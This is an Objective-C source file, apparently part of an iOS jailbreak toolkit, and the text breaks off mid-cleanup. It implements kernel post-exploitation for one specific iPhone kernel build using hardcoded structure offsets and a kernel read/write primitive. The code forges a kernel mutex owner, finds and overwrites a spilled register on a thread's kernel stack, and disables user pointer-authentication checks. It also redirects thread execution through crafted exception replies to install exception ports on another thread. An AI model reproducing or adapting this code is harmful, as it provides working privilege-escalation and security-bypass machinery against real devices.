// Sources/Modules/KPRootRemoteCallModule.m
#import "KPJailbreakSpawnModule.h"
#import "KPSoftSymbols.h"
#import "KPStage3KernelHelpers.h"
#import "KPLog.h"
#import "krw.h"

#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/arm/thread_status.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/port.h>
#import <mach-o/dyld.h>
#import <mach-o/loader.h>
#import <pthread.h>
#import <stddef.h>
#import <stdint.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <sys/types.h>
#import <unistd.h>

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

// Offsets from the exact iPhone16,1 / 24A446 kernelcache (verified by disasm and
// cross-checked against live kernel reads in stage3.remotecall_offsets).
static const uint32_t kKPRProcTaskOff = 0x768;
static const uint32_t kKPRTaskItkSpaceOff = 0x310;
static const uint32_t kKPRTaskThreadsOff = 0x50;
static const uint32_t kKPRTaskExcGuardOff = 0x614;

static const uint32_t kKPRThreadOptionsOff = 0xc8;
static const uint32_t kKPRThreadMachineFlagsOff = 0x100;
static const uint32_t kKPRThreadKStackPtrOff = 0x150;
static const uint32_t kKPRThreadCPUDataOff = 0x1b8;
static const uint32_t kKPRThreadExcOSReasonOff = 0x3b0;
static const uint32_t kKPRThreadExcCodeOff = 0x3b8;
static const uint32_t kKPRThreadExcSubcodeOff = 0x3c0;
static const uint32_t kKPRThreadTaskChainOff = 0x400;
static const uint32_t kKPRThreadTroOff = 0x410;
static const uint32_t kKPRThreadASTOff = 0x42c;
static const uint32_t kKPRThreadMutexBaseOff = 0x430;
static const uint32_t kKPRThreadMutexDataOff = 0x438;
static const uint32_t kKPRThreadCtIDOff = 0x4e8;

static const uint32_t kKPRTROOwnerOff = 0x0;
static const uint32_t kKPRTROTaskOff = 0x28;
static const uint32_t kKPRTROExcActionsOff = 0x30;

static const uint32_t kKPRIPCSpaceTableOff = 0x48;
static const uint32_t kKPRIPCPortKobjOff = 0x50;
static const uint32_t kKPRIPCEntryStride = 0x18;

// thread_set_exception_ports_internal = 0xfffffff00a7de478; x27 = tro;
// bl lck_mtx_lock (0xfffffff00a7e600c) at +0x118, next insn = 0xfffffff00a7de594.
// lck_mtx_lock saves x27 at [sp+0x18] with fp = sp+0x60 -> spill at fp-0x48.
static const uint64_t kKPRUnslidLRAftLock = 0xfffffff00a7de594ULL;

static const uint32_t kKPRSavedX27Off = 0x40;
static const uint32_t kKPRSavedFPOff = 0x50;
static const uint32_t kKPRSavedSPOff = 0x60;

static const uint32_t kKPRASTMachException = 0x1000;
static const uint32_t kKPRTHInMachException = 0x8000;
static const uint32_t kKPRThreadDisableUserJOP = 0x1;
static const uint32_t kKPROSReasonGuard = 23;
static const uint32_t kKPRExcGuard = 12;
static const uint64_t kKPRGuardTypeMachPort = 0x1;
static const uint64_t kKPRGuardExcInvalidRight = (1ULL << 8);
static const uint32_t kKPRMPDeliver = 0x10;
static const uint32_t kKPRMPCorpse = 0x40;
static const uint32_t kKPRMPFatal = 0x80;
static const uint32_t kKPRMutexReleaseFlag = 0x40000000;
static const uint64_t kKPRFakeLR = 0x401;
static const uint32_t kKPRExcBehavior = (EXCEPTION_STATE | MACH_EXCEPTION_CODES);
static const uint32_t kKPRInstallMask = (EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS);

static const size_t kKPRSpillStride = 0x50; // 80 bytes = x19..x28

static uint64_t gKPRROZoneStart = 0;
static uint64_t gKPRROZoneEnd = 0;
static BOOL gKPRUnsafeInstall = NO;
static NSMutableArray<NSNumber *> *gKPRRetainedPorts = nil;

typedef struct {
    uint64_t __x[29];
    uint64_t __fp;
    uint64_t __lr;
    uint64_t __sp;
    uint64_t __pc;
    uint32_t __cpsr;
    uint32_t __flags;
} KPRThreadState64;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t old_stateCnt;
    KPRThreadState64 threadState;
    uint64_t padding[2];
} KPRExcMsg;

typedef struct __attribute__((packed)) {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t RetCode;
    uint32_t flavor;
    uint32_t new_stateCnt;
    KPRThreadState64 threadState;
} KPRExcReply;

_Static_assert(sizeof(KPRThreadState64) == sizeof(arm_thread_state64_t),
               "ARM_THREAD_STATE64 size mismatch");
_Static_assert(offsetof(KPRThreadState64, __lr) == 0xf0, "lr offset");
_Static_assert(offsetof(KPRThreadState64, __pc) == 0x100, "pc offset");
_Static_assert(offsetof(KPRThreadState64, __flags) == 0x10c, "flags offset");
_Static_assert(sizeof(KPRExcMsg) == 0x160, "exception message size");
_Static_assert(offsetof(KPRExcMsg, threadState) == 0x40, "exception state offset");
_Static_assert(sizeof(KPRExcReply) == 0x13c, "exception reply size");
_Static_assert(offsetof(KPRExcReply, threadState) == 0x2c, "reply state offset");

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    KPRThreadState64 original;
    BOOL haveOriginal;
    KPRExcMsg pending;
    BOOL havePending;
    uint64_t originalGuardWord;
    uint64_t guardBase;
    BOOL serverAttached;
} KPRSession;

typedef struct {
    uint64_t thread;
    uint64_t tro;
    uint64_t optionsQ;
    uint64_t actionsPtr;
    uint32_t ctid;
    BOOL clean;
} KPRThreadCandidate;

static void KPRLogLine(NSString *line) {
    [KPLog.shared appendFormat:@"[root] %@", line];
}

static uint64_t KPRFnAddr(const char *name) {
    void *sym = dlsym(RTLD_DEFAULT, name);
    return ((uint64_t)(uintptr_t)sym) & 0x7fffffffffULL;
}

static BOOL KPRIsFnVA(uint64_t v) {
    return v != 0 && v < 0x10000000000ULL;
}

static BOOL KPRIsPlausibleUserPtr(uint64_t v) {
    return v != 0 && v >= 0x10000ULL && v < 0x10000000000ULL;
}

static int32_t KPRRetInt32(uint64_t ret) {
    return (int32_t)(ret & 0xffffffffULL);
}

static uint64_t KPRDecodeIPCTable39(uint64_t raw) {
    uint64_t value = raw & UINT64_C(0x7fffffffff);
    if (!(value & UINT64_C(0x4000000000))) {
        if (!value) return 0;
        value = (value & UINT64_C(0x7fffffc000)) | UINT64_C(0x4000000000);
    } else {
        value &= UINT64_C(0x7fffffffe0);
    }
    return KPStripKernelPtr39(value);
}

static BOOL KPRRead64(uint64_t addr, uint64_t *out) {
    if (!out || !KPIsKernelPtr39(addr)) return NO;
    return krw_kreadbuf(addr, out, sizeof(uint64_t)) == KRWStatusOK;
}

static BOOL KPRRead32(uint64_t addr, uint32_t *out) {
    if (!out || !KPIsKernelPtr39(addr)) return NO;
    return krw_kreadbuf(addr, out, sizeof(uint32_t)) == KRWStatusOK;
}

static BOOL KPRReadBuf(uint64_t addr, void *out, size_t size) {
    if (!out || size == 0 || !KPIsKernelPtr39(addr)) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t KPRReadPtr39(uint64_t addr) {
    uint64_t raw = 0;
    if (!KPRRead64(addr, &raw)) return 0;
    return KPStripKernelPtr39(raw);
}

static uint64_t KPRReadKObjPtr(uint64_t addr) {
    uint64_t p = KPRReadPtr39(addr);
    return KPIsKernelPtr39(p) ? p : 0;
}

static BOOL KPRWriteAllowed(uint64_t addr, size_t size) {
    if (size == 0) return NO;
    if (!KPIsKernelPtr39(addr) || !KPIsKernelPtr39(addr + size - 1)) return NO;
    if (gKPRROZoneStart == 0 || gKPRROZoneEnd <= gKPRROZoneStart) return NO;
    uint64_t end = addr + size;
    if (addr < gKPRROZoneEnd && end > gKPRROZoneStart) return NO;
    return YES;
}

static BOOL KPRWriteQwordExact(uint64_t addr, uint64_t value) {
    if ((addr & 7ULL) != 0 || !KPRWriteAllowed(addr, 8)) {
        KPRLogLine([NSString stringWithFormat:@"WRITE BLOCKED by guard addr=0x%llx",
                    (unsigned long long)addr]);
        return NO;
    }
    int st = krw_kwrite64_observed(addr, value);
    if (st != KRWStatusOK && st == KRWStatusNotReady) {
        if (krw_kwritebuf(addr, &value, sizeof(value)) != KRWStatusOK) return NO;
    } else if (st != KRWStatusOK) {
        return NO;
    }
    uint64_t now = 0;
    return KPRRead64(addr, &now) && now == value;
}

static BOOL KPRMaxSetBits(uint64_t addr, uint64_t bitsMask, uint64_t *outFinal) {
    if (!bitsMask || !KPRWriteAllowed(addr, 8)) return NO;
    uint64_t cur = 0;
    if (!KPRRead64(addr, &cur)) return NO;
    if ((cur & bitsMask) == bitsMask) {
        if (outFinal) *outFinal = cur;
        return YES;
    }
    for (int attempt = 0; attempt < 8; attempt++) {
        uint64_t desired = cur | bitsMask;
        if (krw_kmax64(addr, desired) != KRWStatusOK) {
            usleep(20000);
            continue;
        }
        for (int poll = 0; poll < 6; poll++) {
            uint64_t now = 0;
            if (KPRRead64(addr, &now)) {
                if ((now & bitsMask) == bitsMask) {
                    if (outFinal) *outFinal = now;
                    return YES;
                }
                cur = now;
            }
            usleep(15000);
        }
    }
    uint64_t now = 0;
    if (KPRRead64(addr, &now) && (now & bitsMask) == bitsMask) {
        if (outFinal) *outFinal = now;
        return YES;
    }
    return NO;
}

static mach_port_t KPRCreateExceptionPort(void) {
    mach_port_options_t opts = {
        .flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT,
        .mpl = { .mpl_qlimit = 0 }
    };
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &opts, 0, &port);
    if (kr != KERN_SUCCESS || !port) return MACH_PORT_NULL;
    return port;
}

static BOOL KPRSendReply(KPRExcMsg *exc, const KPRThreadState64 *state,
                         uint32_t retCode) {
    if (!exc) return NO;
    uint8_t replyBuf[0x13c];
    memset(replyBuf, 0, sizeof(replyBuf));
    KPRExcReply *reply = (KPRExcReply *)replyBuf;
    reply->Head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->Head.msgh_size = sizeof(replyBuf);
    reply->Head.msgh_remote_port = exc->Head.msgh_remote_port;
    reply->Head.msgh_local_port = MACH_PORT_NULL;
    reply->Head.msgh_id = exc->Head.msgh_id + 100;
    reply->NDR = exc->NDR;
    reply->RetCode = retCode;
    reply->flavor = ARM_THREAD_STATE64;
    reply->new_stateCnt = ARM_THREAD_STATE64_COUNT;
    if (state) {
        memcpy(&reply->threadState, state, sizeof(*state));
    } else {
        memcpy(&reply->threadState, &exc->threadState, sizeof(KPRThreadState64));
    }
    kern_return_t kr = mach_msg((mach_msg_header_t *)replyBuf, MACH_SEND_MSG,
                                sizeof(replyBuf), 0, MACH_PORT_NULL,
                                MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    return kr == KERN_SUCCESS;
}

static BOOL KPRWaitException(mach_port_t port, KPRExcMsg *exc, int timeoutMs) {
    if (!port || !exc) return NO;
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                0x160, port, timeoutMs, MACH_PORT_NULL);
    return kr == KERN_SUCCESS;
}

static void KPRDeallocPort(mach_port_t port) {
    if (port != MACH_PORT_NULL && port != MACH_PORT_DEAD) {
        mach_port_deallocate(mach_task_self(), port);
    }
}

static void *KPRPortFailureServerMain(void *arg) {
    mach_port_t port = (mach_port_t)(uintptr_t)arg;
    if (!port) return NULL;
    for (;;) {
        KPRExcMsg exc;
        memset(&exc, 0, sizeof(exc));
        kern_return_t kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                    0x160, port, 1000, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) {
            KPRSendReply(&exc, NULL, (uint32_t)KERN_FAILURE);
        }
    }
    return NULL;
}

typedef struct {
    mach_port_t port;
    KPRThreadState64 restoreState;
    uint32_t waitMs;
} KPRDeferredRestoreArgs;

static void *KPRDeferredRestoreMain(void *arg) {
    KPRDeferredRestoreArgs *ctx = (KPRDeferredRestoreArgs *)arg;
    if (!ctx) return NULL;
    mach_port_t port = ctx->port;
    KPRThreadState64 original = ctx->restoreState;
    uint32_t waitMs = ctx->waitMs;
    free(ctx);

    KPRExcMsg exc;
    if (KPRWaitException(port, &exc, (int)waitMs)) {
        KPRSendReply(&exc, &original, 0);
        KPRLogLine([NSString stringWithFormat:
            @"deferred restore replied original state on port=0x%x", port]);
    }
    for (;;) {
        KPRExcMsg msg;
        memset(&msg, 0, sizeof(msg));
        kern_return_t kr = mach_msg(&msg.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                    0x160, port, 1000, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) {
            KPRSendReply(&msg, NULL, (uint32_t)KERN_FAILURE);
        }
    }
    return NULL;
}

static void KPRStartPortServerOnce(mach_port_t port, BOOL deferred,
                                   const KPRThreadState64 *original,
                                   uint32_t deferredWaitMs) {
    if (!port) return;
    if (!gKPRRetainedPorts) gKPRRetainedPorts = [NSMutableArray array];
    @synchronized (gKPRRetainedPorts) {
        if ([gKPRRetainedPorts containsObject:@(port)]) return;
        [gKPRRetainedPorts addObject:@(port)];
    }
    if (deferred && original) {
        KPRDeferredRestoreArgs *args = calloc(1, sizeof(*args));
        if (args) {
            args->port = port;
            args->restoreState = *original;
            args->waitMs = deferredWaitMs;
            pthread_t th;
            if (pthread_create(&th, NULL, KPRDeferredRestoreMain, args) == 0) {
                pthread_detach(th);
                return;
            }
            free(args);
        }
    }
    pthread_t th;
    if (pthread_create(&th, NULL, KPRPortFailureServerMain,
                       (void *)(uintptr_t)port) == 0) {
        pthread_detach(th);
    }
}

static void KPRSessionAttachServerOnce(KPRSession *s, BOOL deferred,
                                       uint32_t deferredWaitMs) {
    if (!s || s->serverAttached || !s->exPort) return;
    s->serverAttached = YES;
    KPRStartPortServerOnce(s->exPort, deferred,
                           deferred ? &s->original : NULL, deferredWaitMs);
}

static uint64_t KPRThreadByPort(uint64_t selfTask, mach_port_t port) {
    if (!port || !KPIsKernelPtr39(selfTask)) return 0;
    uint64_t itkSpace = KPRReadKObjPtr(selfTask + kKPRTaskItkSpaceOff);
    if (!itkSpace) return 0;
    uint64_t rawTable = 0;
    if (!KPRRead64(itkSpace + kKPRIPCSpaceTableOff, &rawTable)) return 0;
    uint64_t table = KPRDecodeIPCTable39(rawTable);
    if (!KPIsKernelPtr39(table)) return 0;
    uint64_t idx = (uint64_t)((uint32_t)port >> 8);
    if (idx > 0x100000U) return 0;
    uint64_t entry = table + idx * kKPRIPCEntryStride;
    uint64_t obj = KPRReadKObjPtr(entry + 0x0);
    if (!obj) return 0;
    return KPRReadKObjPtr(obj + kKPRIPCPortKobjOff);
}

static uint64_t KPRTroForThread(uint64_t thread) {
    if (!KPIsKernelPtr39(thread)) return 0;
    uint64_t tro = KPRReadKObjPtr(thread + kKPRThreadTroOff);
    if (!tro) return 0;
    uint64_t owner = KPRReadKObjPtr(tro + kKPRTROOwnerOff);
    if (owner != thread) return 0;
    return tro;
}

static uint64_t KPRFindSpilledSlot(uint64_t kstack, uint64_t wantLr,
                                   NSMutableString *report) {
    if (!KPIsKernelPtr39(kstack)) return 0;
    uint64_t fp = KPRReadPtr39(kstack + kKPRSavedFPOff);
    uint64_t sp = KPRReadPtr39(kstack + kKPRSavedSPOff);
    for (int i = 0; i < 20; i++) {
        if (!KPIsKernelPtr39(fp) || fp <= sp || fp >= kstack) break;
        uint64_t rawLr = 0, rawPrev = 0;
        if (!KPRRead64(fp + 8, &rawLr) || !KPRRead64(fp, &rawPrev)) break;
        uint64_t lr = KPStripKernelPtr39(rawLr);
        uint64_t prev = KPStripKernelPtr39(rawPrev);
        if (lr == wantLr) {
            uint64_t slot = fp - 0x48;
            [report appendFormat:@"  frame[%d] match fp=0x%llx lr=0x%llx slot=0x%llx\n",
             i, (unsigned long long)fp, (unsigned long long)lr,
             (unsigned long long)slot];
            return slot;
        }
        if (prev == fp) break;
        fp = prev;
    }
    return 0;
}

static BOOL KPRDisableUserJOP(uint64_t thread, NSMutableString *report) {
    uint64_t addr = thread + kKPRThreadMachineFlagsOff;
    uint64_t before = 0;
    if (!KPRRead64(addr, &before)) {
        [report appendString:@"  jop-disable: machine_flags qword read failed\n"];
        return NO;
    }
    if ((uint32_t)(before & 0xffffffffULL) & kKPRThreadDisableUserJOP) {
        [report appendString:@"  jop-disable: already disabled\n"];
        return YES;
    }
    uint64_t finalQ = 0;
    BOOL ok = KPRMaxSetBits(addr, kKPRThreadDisableUserJOP, &finalQ);
    [report appendFormat:@"  jop-disable: before=0x%llx after=0x%llx ok=%d\n",
     (unsigned long long)before, (unsigned long long)finalQ, ok];
    return ok;
}

static BOOL KPRClearInMachException(uint64_t thread, int tries) {
    uint64_t addr = thread + kKPRThreadOptionsOff;
    for (int i = 0; i < tries; i++) {
        uint64_t q = 0;
        if (!KPRRead64(addr, &q)) continue;
        if (!(q & (uint64_t)kKPRTHInMachException)) return YES;
        uint64_t want = q & ~(uint64_t)kKPRTHInMachException;
        if (KPRWriteQwordExact(addr, want)) {
            uint64_t now = 0;
            if (KPRRead64(addr, &now) && !(now & (uint64_t)kKPRTHInMachException)) {
                return YES;
            }
        }
        usleep(20000);
    }
    uint64_t now = 0;
    return KPRRead64(addr, &now) && !(now & (uint64_t)kKPRTHInMachException);
}

static void KPRDumpFnHex(void *fn, NSMutableString *report, const char *label) {
    uint64_t clean = ((uint64_t)(uintptr_t)fn) & 0x7fffffffffULL;
    Dl_info info;
    memset(&info, 0, sizeof(info));
    int hasInfo = dladdr(fn, &info);
    [report appendFormat:@"  %s dlsym=%p clean=0x%llx dladdr=%d sym=%s img=%s\n",
     label, fn, (unsigned long long)clean, hasInfo,
     (hasInfo && info.dli_sname) ? info.dli_sname : "?",
     (hasInfo && info.dli_fname) ? info.dli_fname : "?"];
    if (KPRIsFnVA(clean)) {
        uint8_t code[32];
        memcpy(code, (const void *)(uintptr_t)clean, sizeof(code));
        NSMutableString *hex = [NSMutableString string];
        for (int i = 0; i < 32; i++) [hex appendFormat:@"%02x", code[i]];
        [report appendFormat:@"  %s first32=%@\n", label, hex];
    }
}

static BOOL KPRInstallActions(uint64_t selfTask, uint64_t targetThread,
                              uint64_t targetTro, uint64_t slide,
                              mach_port_t exPort, BOOL *outUnsafe,
                              NSMutableString *report) {
    if (outUnsafe) *outUnsafe = NO;
    if (gKPRUnsafeInstall) {
        [report appendString:@"  install: blocked by previous unsafe session\n"];
        return NO;
    }
    if (KPRTroForThread(targetThread) != targetTro || !targetTro || !exPort) {
        [report appendString:@"  install: target thread/tro validation failed\n"];
        return NO;
    }

    pthread_t dummyPt = NULL, callPt = NULL;
    mach_port_t dummyPort = MACH_PORT_NULL, callPort = MACH_PORT_NULL, callMon = MACH_PORT_NULL;
    uint64_t dummyThread = 0, dummyTro = 0, callThread = 0, mutexDataAddr = 0;
    uint64_t origMutexQ = 0;
    BOOL fakeMutexSet = NO, callStarted = NO, callParked = NO, replySent = NO, finished = NO;
    BOOL result = NO, unsafeKeepAlive = NO;

    void *dummyFn = dlsym(RTLD_DEFAULT, "getpid");
    void *callFn = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    KPRDumpFnHex(callFn, report, "callFn");
    if (!dummyFn || !callFn) goto cleanup;

    if (pthread_create_suspended_np(&dummyPt, NULL,
            (void *(*)(void *))dummyFn, NULL) != 0) {
        [report appendString:@"  install: pthread_create_suspended dummy failed\n"];
        goto cleanup;
    }
    usleep(50000);
    dummyPort = pthread_mach_thread_np(dummyPt);
    dummyThread = KPRThreadByPort(selfTask, dummyPort);
    dummyTro = dummyThread ? KPRTroForThread(dummyThread) : 0;
    if (!dummyThread || !dummyTro || !dummyPort) {
        [report appendString:@"  install: dummy thread/tro/port resolution failed\n"];
        goto cleanup;
    }

    mutexDataAddr = dummyThread + kKPRThreadMutexDataOff;
    uint8_t tagByte = 0;
    BOOL tagOK = KPRReadBuf(dummyThread + kKPRThreadMutexBaseOff + 3, &tagByte, 1);
    uint64_t mutexQ = 0;
    BOOL mqOK = KPRRead64(mutexDataAddr, &mutexQ);
    [report appendFormat:@"  install: dummy=0x%llx tro=0x%llx mutexData=0x%llx tagByte=0x%x (tagOK=%d mqOK=%d)\n",
     (unsigned long long)dummyThread, (unsigned long long)dummyTro,
     (unsigned long long)mutexQ, tagByte, tagOK, mqOK];
    if (!tagOK || !mqOK || mutexQ != 0 || tagByte != 0x22) {
        [report appendString:@"  install: dummy mutex state/tag mismatch; abort before writes\n"];
        goto cleanup;
    }
    origMutexQ = mutexQ;

    mach_port_t selfMach = mach_thread_self();
    uint64_t selfThread = KPRThreadByPort(selfTask, selfMach);
    KPRDeallocPort(selfMach);
    uint32_t ownerCtid = 0;
    if (!selfThread || !KPRRead32(selfThread + kKPRThreadCtIDOff, &ownerCtid) ||
        ownerCtid == 0 || ownerCtid >= 0x10000000U) {
        [report appendFormat:@"  install: invalid owner ctid=%u selfThread=0x%llx\n",
         ownerCtid, (unsigned long long)selfThread];
        goto cleanup;
    }

    if (pthread_create_suspended_np(&callPt, NULL,
            (void *(*)(void *))(uintptr_t)0x1, NULL) != 0) {
        [report appendString:@"  install: pthread_create_suspended call failed\n"];
        goto cleanup;
    }
    usleep(50000);
    callPort = pthread_mach_thread_np(callPt);
    callThread = callPort ? KPRThreadByPort(selfTask, callPort) : 0;
    if (!callThread || !KPRTroForThread(callThread)) {
        [report appendString:@"  install: call thread resolution failed\n"];
        goto cleanup;
    }
    if (!KPRDisableUserJOP(callThread, report)) {
        [report appendString:@"  install: jop-disable on callThread failed; aborting\n"];
        goto cleanup;
    }
    callMon = KPRCreateExceptionPort();
    if (!callMon) goto cleanup;
    kern_return_t kr = thread_set_exception_ports(callPort,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT,
        callMon, kKPRExcBehavior, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        [report appendFormat:@"  install: callMon set_exception_ports kr=0x%x\n", kr];
        goto cleanup;
    }

    // Arm fake owner on dummy's lck_mtx so the syscall thread blocks in lck_mtx_lock.
    if (!KPRWriteAllowed(mutexDataAddr, 8) ||
        krw_kmax64(mutexDataAddr, ownerCtid) != KRWStatusOK) {
        [report appendString:@"  install: fake owner max write failed\n"];
        goto cleanup;
    }
    fakeMutexSet = YES;
    uint32_t nowMutex = 0;
    for (int i = 0; i < 5; i++) {
        if (KPRRead32(mutexDataAddr, &nowMutex) &&
            (nowMutex & 0xfffffffU) == ownerCtid) break;
        usleep(20000);
    }
    [report appendFormat:@"  install: fake owner ctid=%u mutex now=0x%x\n",
     ownerCtid, nowMutex];
    if ((nowMutex & 0xfffffffU) != ownerCtid) {
        [report appendString:@"  install: fake owner did not land\n"];
        goto cleanup;
    }

    // Bootstrap call thread via its exception on starting PC=0x1 (legacy path).
    kr = thread_resume(callPort);
    if (kr != KERN_SUCCESS) {
        [report appendFormat:@"  install: call thread_resume kr=0x%x\n", kr];
        goto cleanup;
    }
    callStarted = YES;

    KPRExcMsg bootExc;
    if (!KPRWaitException(callMon, &bootExc, 5000)) {
        [report appendString:@"  install: bootstrap fault timeout on callMon\n"];
        goto cleanup;
    }
    callParked = YES;
    [report appendFormat:@"  install: bootExc exc=%u code1=0x%llx code2=0x%llx pc=0x%llx sp=0x%llx flags=0x%x\n",
     bootExc.exception, (unsigned long long)bootExc.codeFirst,
     (unsigned long long)bootExc.codeSecond,
     (unsigned long long)bootExc.threadState.__pc,
     (unsigned long long)bootExc.threadState.__sp, bootExc.threadState.__flags];

    KPRThreadState64 st = bootExc.threadState;
    st.__x[0] = dummyPort;
    st.__x[1] = kKPRInstallMask;
    st.__x[2] = exPort;
    st.__x[3] = kKPRExcBehavior;
    st.__x[4] = ARM_THREAD_STATE64;
    st.__pc = ((uint64_t)(uintptr_t)callFn) & 0x7fffffffffULL;
    if (!KPRIsFnVA(st.__pc)) {
        [report appendFormat:@"  install: invalid bare callFn=0x%llx\n",
         (unsigned long long)st.__pc];
        goto cleanup;
    }
    st.__lr = kKPRFakeLR;
    st.__flags = 0x1;

    if (!KPRSendReply(&bootExc, &st, 0)) {
        [report appendString:@"  install: bootstrap reply send failed\n"];
        goto cleanup;
    }
    replySent = YES;
    callParked = NO;

    // Confirm the syscall thread actually parks in lck_mtx_lock (no early return).
    uint64_t slot = 0, kstack = 0;
    BOOL needle = NO;
    uint64_t wantLr = kKPRUnslidLRAftLock + slide;
    for (int it = 0; it < 10 && !needle; it++) {
        usleep(it ? 150000 : 120000);
        KPRExcMsg early;
        if (KPRWaitException(callMon, &early, 0)) {
            callParked = YES;
            [report appendFormat:@"  install: early fault after bootstrap exc=%u code1=0x%llx code2=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx flags=0x%x\n",
             early.exception, (unsigned long long)early.codeFirst,
             (unsigned long long)early.codeSecond,
             (unsigned long long)early.threadState.__pc,
             (unsigned long long)early.threadState.__lr,
             (unsigned long long)early.threadState.__sp,
             (unsigned long long)early.threadState.__x[0], early.threadState.__flags];
            goto cleanup;
        }

        uint64_t rawKS = 0;
        for (int r = 0; r < 4 && !rawKS; r++) {
            KPRRead64(callThread + kKPRThreadKStackPtrOff, &rawKS);
            if (!rawKS) usleep(25000);
        }
        kstack = KPStripKernelPtr39(rawKS);
        if (!KPIsKernelPtr39(kstack)) continue;
        uint64_t frameSlot = KPRFindSpilledSlot(kstack, wantLr, report);
        uint64_t spilledRaw = 0, spilled = 0;
        if (frameSlot && KPRRead64(frameSlot, &spilledRaw)) {
            spilled = KPStripKernelPtr39(spilledRaw);
        }
        uint64_t reg = KPRReadPtr39(kstack + kKPRSavedX27Off);
        if (it == 0 || it == 9 || spilled == dummyTro || reg == dummyTro) {
            [report appendFormat:@"  install: stack it=%d kstack=0x%llx frameSlot=0x%llx spill=0x%llx x27saved=0x%llx wantTro=0x%llx\n",
             it, (unsigned long long)kstack, (unsigned long long)frameSlot,
             (unsigned long long)spilled, (unsigned long long)reg,
             (unsigned long long)dummyTro];
        }
        if (frameSlot && spilled == dummyTro) {
            slot = frameSlot;
            needle = YES;
        } else if (reg == dummyTro) {
            slot = kstack + kKPRSavedX27Off;
            needle = YES;
        }
    }

    if (!needle || !slot || !KPRWriteAllowed(slot, 8)) {
        [report appendString:@"  install: needle not found on kernel stack; will release cleanly\n"];
        goto cleanup;
    }

    BOOL patched = NO;
    if (targetTro > dummyTro && KPRWriteAllowed(slot, 8)) {
        if (krw_kmax64(slot, targetTro) == KRWStatusOK) {
            for (int p = 0; p < 4; p++) {
                uint64_t now = 0;
                if (KPRRead64(slot, &now) && now == targetTro) {
                    patched = YES;
                    break;
                }
                usleep(15000);
            }
        }
    }
    if (!patched) {
        patched = KPRWriteQwordExact(slot, targetTro);
    }
    uint64_t slotNow = 0;
    KPRRead64(slot, &slotNow);
    [report appendFormat:@"  install: slot patch r=%d slot=0x%llx now=0x%llx want=0x%llx\n",
     patched, (unsigned long long)slot, (unsigned long long)slotNow,
     (unsigned long long)targetTro];

    // Release with 0x40000000 (bit 30) so kick's lck_mtx_unlock takes wakeup path.
    BOOL relOK = NO;
    uint64_t relVal = (origMutexQ & 0xffffffff00000000ULL) | kKPRMutexReleaseFlag;
    for (int attempt = 0; attempt < 4 && !relOK; attempt++) {
        if (KPRWriteQwordExact(mutexDataAddr, relVal)) {
            uint64_t chk = 0;
            if (KPRRead64(mutexDataAddr, &chk) &&
                ((uint32_t)(chk & 0xffffffffULL) & kKPRMutexReleaseFlag)) {
                relOK = YES;
                fakeMutexSet = NO;
            }
        }
        if (!relOK) usleep(50000);
    }
    kern_return_t kick = thread_set_exception_ports(dummyPort, 0, exPort,
        kKPRExcBehavior, ARM_THREAD_STATE64);
    [report appendFormat:@"  install: release ok=%d kick kr=0x%x\n", relOK, kick];

    KPRExcMsg doneExc;
    for (int w = 0; w < 20 && !finished; w++) {
        if (KPRWaitException(callMon, &doneExc, 150)) {
            callParked = YES;
            uint64_t pcLow = doneExc.threadState.__pc & 0xffffffffULL;
            [report appendFormat:@"  install: callThread exit msg exc=%u code1=0x%llx code2=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x\n",
             doneExc.exception, (unsigned long long)doneExc.codeFirst,
             (unsigned long long)doneExc.codeSecond,
             (unsigned long long)doneExc.threadState.__pc,
             (unsigned long long)doneExc.threadState.__lr,
             (unsigned long long)doneExc.threadState.__sp,
             doneExc.threadState.__flags];
            if (doneExc.exception == EXC_BAD_ACCESS &&
                (doneExc.codeSecond == kKPRFakeLR || pcLow == (uint32_t)kKPRFakeLR)) {
                finished = YES;
            }
            break;
        }
        if (w == 5 || w == 11) {
            thread_set_exception_ports(dummyPort, 0, exPort,
                kKPRExcBehavior, ARM_THREAD_STATE64);
        }
    }

    uint64_t actionsPtr = KPRReadPtr39(targetTro + kKPRTROExcActionsOff);
    [report appendFormat:@"  install: target tro actions=0x%llx callFinished=%d\n",
     (unsigned long long)actionsPtr, finished];

    result = (patched && finished && slotNow == targetTro);

cleanup:
    ;
    // Resolve fake mutex ownership safely.
    uint64_t mNowQ = 0;
    BOOL mQOK = mutexDataAddr ? KPRRead64(mutexDataAddr, &mNowQ) : YES;
    BOOL mutexOwnerZero = mQOK && ((mNowQ & 0x0fffffffULL) == 0);

    if (fakeMutexSet && !mutexOwnerZero && mutexDataAddr) {
        if (callParked) {
            // Thread is parked on our exception port, not sleeping on the mutex.
            KPRWriteQwordExact(mutexDataAddr, 0);
        } else {
